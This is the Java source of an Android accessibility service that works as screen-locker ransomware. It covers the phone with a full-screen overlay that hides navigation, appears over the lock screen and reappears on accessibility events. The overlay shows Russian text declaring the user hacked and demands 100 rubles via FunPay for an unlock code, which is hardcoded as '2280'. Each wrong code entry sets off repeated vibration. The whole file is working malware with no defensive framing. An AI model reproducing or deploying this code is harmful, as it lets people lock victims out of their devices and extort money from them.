package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    public static LockerService instance;
    private WindowManager windowManager;
    private View lockView;
    private Vibrator vibrator;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
    }

    public void showLockNow() {
        if (lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN | 
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN |
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 150, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 50);

        TextView ransomText = new TextView(this);
        ransomText.setText("Чтобы получить код разблокировки, оплати 100 рублей на FunPay.\n\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        // ТЕКСТ ОШИБКИ
        TextView errorText = new TextView(this);
        errorText.setText("Неверный код");
        errorText.setTextSize(20);
        errorText.setTextColor(0xFFFF0000);
        errorText.setGravity(Gravity.CENTER);
        errorText.setPadding(0, 0, 0, 30);
        errorText.setVisibility(View.GONE);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);
        input.setTextSize(20);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");
        btn.setTextSize(18);

        layout.addView(title);
        layout.addView(ransomText);
        layout.addView(errorText); 
        layout.addView(input);
        layout.addView(btn);

        btn.setOnClickListener(v -> {
            try {
                String entered = input.getText().toString().trim();
                
                if (entered.isEmpty()) {
                    errorText.setText("Введи код!");
                    errorText.setVisibility(View.VISIBLE);
                    return;
                }

                if (entered.equals(password)) {
                    isLocked = false;
                    if (windowManager != null && lockView != null) {
                        windowManager.removeView(lockView);
                        lockView = null;
                    }
                } else {
                    input.setText("");
                    errorText.setText("Неверный код");
                    errorText.setVisibility(View.VISIBLE);
                    
                    try {
                        startVibration();
                    } catch (Exception ex) {}
                }
            } catch (Exception e) {
                // Ничего
            }
        });

        lockView = layout;
        try {
            windowManager.addView(lockView, params);
            
            lockView.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
                windowManager.updateViewLayout(lockView, params);
            }
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void startVibration() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 500, 200, 500, 200, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    @Override
    public void onInterrupt() {
        if (windowManager != null && lockView != null) {
            windowManager.removeView(lockView);
            lockView = null;
        }
    }
}
